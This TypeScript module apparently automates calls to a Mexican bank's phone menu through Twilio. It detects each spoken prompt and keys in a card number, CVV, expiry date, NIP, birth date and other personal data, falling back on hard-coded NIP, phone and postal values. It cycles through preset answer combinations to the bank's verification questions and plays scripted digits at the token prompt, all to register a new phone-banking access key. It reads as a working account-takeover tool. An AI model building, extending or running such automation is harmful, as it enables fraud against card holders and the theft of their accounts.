import twilio from "twilio";
import { isInvalidSpeech, isUnreceivedSpeech, listenThen } from "./twiml";

export const FIXED_CLAVE_NIP = "2402";
export const FIXED_CLAVE_PHONE = "9994357898";
export const FIXED_CLAVE_CP = "86250";
export const FIXED_CLAVE_TOKEN = process.env.CLAVE_TOKEN ?? "222";

export const MAX_QUESTION_CALLBACKS = 40;
export const MAX_RETRIES_PER_QUESTION = 3;
export const MAX_CLAVE_CALL_ATTEMPTS = 8;

export const CLAVE_COMBINATIONS: Array<Partial<Record<QuestionKey, string>>> = [
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", hipotecario: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "1", otrasTarjetas: "1", compra: "2", hipotecario: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "1", hipotecario: "2", banca: "1" },
  { retiros: "1", cuantasCredito: "0", otrasTarjetas: "1", compra: "1", hipotecario: "2", banca: "1" },
];

export type ClavePhase =
  | "greeting" | "prefix" | "flow" | "clave1" | "clave2" | "created" | "done";

export type QuestionKey =
  | "card" | "vencimiento" | "cvv" | "fechaNac" | "edad" | "cp" | "telefono"
  | "nip" | "banca" | "retiros" | "cuantasCredito" | "otrasTarjetas"
  | "compra" | "otraCompra" | "hipotecario" | "automotriz" | "token";

export type ClaveFailReason =
  | "invalid_prefix_response" | "question_attempts_exhausted" | "questionnaire_limit"
  | "no_response" | "twilio_call_failed" | "transfer" | "card_blocked" | "card_invalid"
  | "clave_block" | "clave_already_set" | "combos_exhausted" | "ivr_hangup"
  | "service_unavailable" | "max_retries_exceeded" | "success" | "unknown";

export interface ClaveInputs {
  card: string; expiry: string; cvv: string; nip: string;
  birthDate: string; age: string; postalCode: string; phone: string;
}

export interface ClaveState {
  phase: ClavePhase;
  prefixStep: number;
  attempts: Partial<Record<QuestionKey, number>>;
  qcount: number;
  succeeded: boolean;
  failReason?: ClaveFailReason;
  tokenDancing: boolean;
  tokenDancingCount?: number;
  lastSpeech?: string;
  combo?: Partial<Record<QuestionKey, string>>;
  comboIndex?: number;
  optionIndex?: number;
  claveReplay?: boolean;
  lastAnswer?: string;
  currentQuestion?: QuestionKey;
  resendCount?: number;
  pendingSaldo?: boolean;
}

export interface ClavePrefix { responses: string[]; ignoreInvalid: boolean }

export interface BuildClaveResult {
  xml: string; state: ClaveState; justSucceeded: boolean; finished: boolean;
}

// ── FRASES EXACTAS DEL GUION ─────────────────────────────────────────
// El orden importa: primero lo que se ignora y el cierre, al final la tarjeta.

const IGNORE =
  /n[uú]mero\s+inv[aá]lido|no\s+podemos\s+continuar\s+sin\s+una\s+respuesta|es\s+la\s+llave\s+que\s+le\s+permite\s+acceder/i;
const SERVICE_UNAVAILABLE =
  /servicio\s+no\s+se\s+encuentra\s+disponible|ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i;
const SUCCESS_ASSIGN =
  /se\s+realizar[aá]\s+la\s+asignaci[oó]n\s+de\s+tu\s+clave|asignaci[oó]n\s+de\s+tu\s+clave\s+de\s+acceso/i;
const CONFIRM_CLAVE = /conf[ií]rmala\s+repti[eé]ndola|conf[ií]rmala\s+nuevamente/i;
const ASK_CLAVE = /captura\s+tu\s+clave\s+de\s+acceso/i;
const RULES_CONTINUE =
  /no\s+debe\s+tener\s+m[aá]s\s+de\s+dos\s+n[uú]meros\s+consecutivos|para\s+continuar,?\s+marca\s+2/i;

const ASK_MORTGAGE = /hipotecario/i;
const ASK_ONLINE = /banca\s+en\s+l[ií]nea|banca\s+por\s+internet/i;
const ASK_PURCHASE = /comercio\s+f[ií]sico/i;
const ASK_WITHDRAW = /retiros?\s+de\s+efectivo|\bretiros?\b/i;
const ASK_OTHER_CARDS = /otras\s+tarjetas|manejas\s+otras|tarjetas\s+adicionales/i;
const ASK_CARD_COUNT = /tarjetas\s+de\s+cr[eé]dito|n[uú]mero\s+de\s+tarjetas/i;
const ASK_CP = /c[oó]digo\s+postal|cinco\s+d[ií]gitos/i;
const ASK_PHONE = /tel[eé]fono|telef[oó]nico|clave\s+lada/i;
const ASK_AGE = /\bedad\b/i;
const ASK_BIRTH = /nacimiento/i;
const ASK_NIP = /\bnip\b/i;
const ASK_CVV = /tres\s+[uú]ltimos|tu\s+firma/i;
const ASK_EXPIRY = /vencimiento|mes\s+y\s+a[ñn]o|dos\s+d[ií]gitos\s+para\s+el\s+mes/i;
const TOKEN_PHRASE = /para\s+capturar\s+tu\s+token|generar\s+tu\s+token\s+celular/i;
const ASK_CARD = /n[uú]mero\s+de\s+cuenta/i;
// Opcion del menu: se navega 5 y 2 aqui, no antes.
const MENU_CUE = /clave\s+de\s+acceso\s+telef|obtener\s+o\s+cambiar\s+tu\s+clave/i;

const QUESTION_RX: Array<[QuestionKey, RegExp]> = [
  ["card", ASK_CARD], ["token", TOKEN_PHRASE], ["vencimiento", ASK_EXPIRY],
  ["cvv", ASK_CVV], ["nip", ASK_NIP], ["fechaNac", ASK_BIRTH], ["edad", ASK_AGE],
  ["telefono", ASK_PHONE], ["cp", ASK_CP], ["cuantasCredito", ASK_CARD_COUNT],
  ["otrasTarjetas", ASK_OTHER_CARDS], ["retiros", ASK_WITHDRAW],
  ["compra", ASK_PURCHASE], ["banca", ASK_ONLINE], ["hipotecario", ASK_MORTGAGE],
];

export function classifyQuestion(speech: string): QuestionKey | null {
  const s = speech ?? "";
  for (const [key, rx] of QUESTION_RX) if (rx.test(s)) return key;
  return null;
}

const PROMPT_END =
  /marca(?:r)?\b|\bdigita\b|\bdigite\b|\bescribe\b|\bcaptura\b|\bescucha\b|\bpresiona\b|\boprime\b/i;
const YESNO_KEYS = new Set<QuestionKey>([
  "cuantasCredito", "otrasTarjetas", "compra", "hipotecario", "banca", "retiros",
]);

export function isPromptComplete(key: QuestionKey, speech: string): boolean {
  if (YESNO_KEYS.has(key)) return /\bmarca\s*(?:1|uno|2|dos)\b/i.test(speech) || PROMPT_END.test(speech);
  return PROMPT_END.test(speech);
}

export function isTransferPhrase(speech: string): boolean {
  return /ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i.test(speech ?? "");
}

export function isServiceUnavailablePhrase(speech: string): boolean {
  return SERVICE_UNAVAILABLE.test(speech ?? "");
}

export function isClaveAlreadySetPhrase(speech: string): boolean {
  return /clave\s+ya\s+(?:existe|est[aá]\s+registrada)|ya\s+(?:tienes|cuentas\s+con)\s+una\s+clave/i.test(speech ?? "");
}

export function isSameClavePhrase(speech: string): boolean {
  return /no\s+puede\s+ser\s+igual|clave\s+distinta/i.test(speech ?? "");
}

export function isCreatedPhrase(speech: string): boolean {
  return SUCCESS_ASSIGN.test(speech ?? "");
}

export const isSuccessPhrase = isCreatedPhrase;

// ── DATOS ────────────────────────────────────────────────────────────

export function initialClaveState(): ClaveState {
  return {
    phase: "greeting", prefixStep: 0, attempts: {}, qcount: 0,
    succeeded: false, tokenDancing: false,
  };
}

// Paso 1 del guion: 1 s, 5, 1 s, 2.
export function buildClavePrefix(_inputs: ClaveInputs): ClavePrefix {
  return { responses: ["ww5ww2"], ignoreInvalid: true };
}

function ageFromBirthDate(birthDate: string): string {
  const dd = Number(birthDate.slice(0, 2));
  const mm = Number(birthDate.slice(2, 4));
  const yyyy = Number(birthDate.slice(4, 8));
  const now = new Date();
  let age = now.getFullYear() - yyyy;
  if (now.getMonth() + 1 < mm || (now.getMonth() + 1 === mm && now.getDate() < dd)) age--;
  return String(Math.max(0, age));
}

function claveNueva(inputs: ClaveInputs, newClave?: string): string {
  const raw = (newClave ?? "").replace(/\D/g, "");
  if (raw.length === 6) return raw;
  const nip = (inputs.nip || FIXED_CLAVE_NIP).replace(/\D/g, "").slice(0, 4);
  return `${nip}0000`;
}

function digitsOnly(value: string): string {
  return String(value ?? "").replace(/\D/g, "");
}

function yesNo(key: QuestionKey, state: ClaveState): string {
  return state.combo?.[key] ?? (key === "cuantasCredito" ? "0" : "2");
}

// ── EMISION ──────────────────────────────────────────────────────────

function finish(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  ok: boolean,
  reason?: ClaveFailReason,
): BuildClaveResult {
  response.hangup();
  state.phase = "done";
  state.succeeded = ok;
  if (!ok) state.failReason = reason ?? "unknown";
  state.combo = undefined;
  state.tokenDancing = false;
  return { xml: response.toString(), state, justSucceeded: ok, finished: true };
}

function keepListening(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  actionBaseUrl: string,
): BuildClaveResult {
  listenThen(response, actionBaseUrl);
  return { xml: response.toString(), state, justSucceeded: false, finished: false };
}

function play(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  digits: string,
  lead = "wwww",
): void {
  const clean = digitsOnly(digits);
  if (!clean) return;
  // Se guarda para poder reenviar si el IVR dice que no la recibio.
  state.lastAnswer = clean;
  response.play({ digits: `ww${clean}` });
}

// ── PRINCIPAL ────────────────────────────────────────────────────────

export function buildClaveTwiml(params: {
  inputs: ClaveInputs;
  speech?: string;
  speechResult?: string;
  state: ClaveState | null;
  actionBaseUrl: string;
  includeToken: boolean;
  newClave?: string;
  seed?: string;
  comboIndex?: number;
  optionIndex?: number;
}): BuildClaveResult {
  const speech = params.speech ?? params.speechResult ?? "";
  const { inputs, actionBaseUrl } = params;
  const response = new twilio.twiml.VoiceResponse();

  const state: ClaveState = params.state
    ? { ...params.state, attempts: { ...params.state.attempts } }
    : initialClaveState();

  if (state.phase === "done") {
    response.hangup();
    return { xml: response.toString(), state, justSucceeded: false, finished: true };
  }

  const s = (speech ?? "").toLowerCase();
  state.lastSpeech = speech;

  // ── arranque: paso 1 ──
  if (state.phase === "greeting") {
    state.phase = "prefix";
    return keepListening(state, response, actionBaseUrl);
  }
  if (state.phase === "prefix") {
    const prefix = buildClavePrefix(inputs);
    response.play({ digits: prefix.responses[0]! });
    state.phase = "flow";
    return keepListening(state, response, actionBaseUrl);
  }

  state.qcount++;
  if (state.qcount > MAX_QUESTION_CALLBACKS) {
    return finish(state, response, false, "questionnaire_limit");
  }

  // ── cierre ──
  if (/tu\s+llamada\s+ser[aá]\s+transferida|ser[aá]\s+transferida\s+a\s+un\s+ejecutivo/i.test(s)) {
    return finish(state, response, false, "transfer");
  }
  if (SERVICE_UNAVAILABLE.test(s)) {
    return finish(state, response, false, "service_unavailable");
  }
  if (SUCCESS_ASSIGN.test(s)) {
    response.pause({ length: 2 });
    return finish(state, response, true, "success");
  }
  if (isClaveAlreadySetPhrase(speech)) {
    return finish(state, response, true, "clave_already_set");
  }
  if (isSameClavePhrase(speech)) {
    return finish(state, response, false, "clave_block");
  }

  // ── reglas: solo la frase que pide continuar ──
  if (RULES_CONTINUE.test(s)) {
    response.play({ digits: "ww2" });
    return keepListening(state, response, actionBaseUrl);
  }

  // ── clave: captura y confirmación ──
  if (CONFIRM_CLAVE.test(s)) {
    play(state, response, claveNueva(inputs, params.newClave));
    state.phase = "created";
    return keepListening(state, response, actionBaseUrl);
  }
  if (ASK_CLAVE.test(s)) {
    play(state, response, claveNueva(inputs, params.newClave));
    state.phase = "clave1";
    return keepListening(state, response, actionBaseUrl);
  }

  // ── menu: la tarjeta no se manda aqui o el 0 se toma como opcion ──
  if (MENU_CUE.test(s)) {
    response.play({ digits: "ww5wwww2" });
    return keepListening(state, response, actionBaseUrl);
  }

  // ── tarjeta y token: van antes que todo lo demas para no quedar tapados.
  // El token puede no aparecer (pasos 3-5 opcionales); si no sale, no pasa nada.
  if (ASK_CARD.test(s)) {
    play(state, response, digitsOnly(inputs.card));
    return keepListening(state, response, actionBaseUrl);
  }
  if (TOKEN_PHRASE.test(s)) {
    response.play({ digits: "wwwww2wwww222wwwwww222" });
    state.tokenDancing = true;
    return keepListening(state, response, actionBaseUrl);
  }

  // ── datos y sí/no: el orden es aleatorio, cada frase se detecta sola ──
  if (ASK_MORTGAGE.test(s)) { play(state, response, yesNo("hipotecario", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_ONLINE.test(s)) { play(state, response, yesNo("banca", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_PURCHASE.test(s)) { play(state, response, yesNo("compra", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_WITHDRAW.test(s)) { play(state, response, yesNo("retiros", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_OTHER_CARDS.test(s)) { play(state, response, yesNo("otrasTarjetas", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_CARD_COUNT.test(s)) { play(state, response, yesNo("cuantasCredito", state)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_CP.test(s)) { play(state, response, digitsOnly(inputs.postalCode || FIXED_CLAVE_CP)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_PHONE.test(s)) { play(state, response, digitsOnly(inputs.phone || FIXED_CLAVE_PHONE)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_AGE.test(s)) { play(state, response, ageFromBirthDate(inputs.birthDate)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_BIRTH.test(s)) { play(state, response, digitsOnly(inputs.birthDate)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_NIP.test(s)) { play(state, response, digitsOnly(inputs.nip || FIXED_CLAVE_NIP)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_CVV.test(s)) { play(state, response, digitsOnly(inputs.cvv)); return keepListening(state, response, actionBaseUrl); }
  if (ASK_EXPIRY.test(s)) { play(state, response, digitsOnly(inputs.expiry)); return keepListening(state, response, actionBaseUrl); }

  // ── "no fue recibida" / "numero invalido": reenviar lo ultimo, si lo hay ──
  if (isUnreceivedSpeech(speech) || isInvalidSpeech(speech)) {
    if (state.lastAnswer) {
      response.play({ digits: `w${state.lastAnswer}` });
      return keepListening(state, response, actionBaseUrl);
    }
    return keepListening(state, response, actionBaseUrl);
  }

  // ── ruido e intermedios: seguir escuchando ──
  if (IGNORE.test(s) || isInvalidSpeech(speech) || isUnreceivedSpeech(speech)) {
    return keepListening(state, response, actionBaseUrl);
  }

  // ── respaldo por repeticion: texto destrozado, pero la pregunta insiste ──
  // A la tercera vuelta sin coincidencia se contesta igual con el dato pendiente.
  if (state.currentQuestion) {
    state.resendCount = (state.resendCount ?? 0) + 1;
    if (state.resendCount >= 3) {
      const key = state.currentQuestion;
      state.resendCount = 0;
      const LEAD = "wwww";
      if (key === "card") play(state, response, digitsOnly(inputs.card), "wwwwwwww");
      else if (key === "vencimiento") play(state, response, digitsOnly(inputs.expiry), LEAD);
      else if (key === "cvv") play(state, response, digitsOnly(inputs.cvv), LEAD);
      else if (key === "nip") play(state, response, digitsOnly(inputs.nip || FIXED_CLAVE_NIP), LEAD);
      else if (key === "fechaNac") play(state, response, digitsOnly(inputs.birthDate), LEAD);
      else if (key === "edad") play(state, response, digitsOnly(inputs.age || ageFromBirthDate(inputs.birthDate)), LEAD);
      else if (key === "cp") play(state, response, digitsOnly(inputs.postalCode || FIXED_CLAVE_CP), LEAD);
      else if (key === "telefono") play(state, response, digitsOnly(inputs.phone || FIXED_CLAVE_PHONE), LEAD);
      else if (YESNO_KEYS.has(key)) play(state, response, yesNo(key, state), LEAD);
      return keepListening(state, response, actionBaseUrl);
    }
  }

  return keepListening(state, response, actionBaseUrl);
}
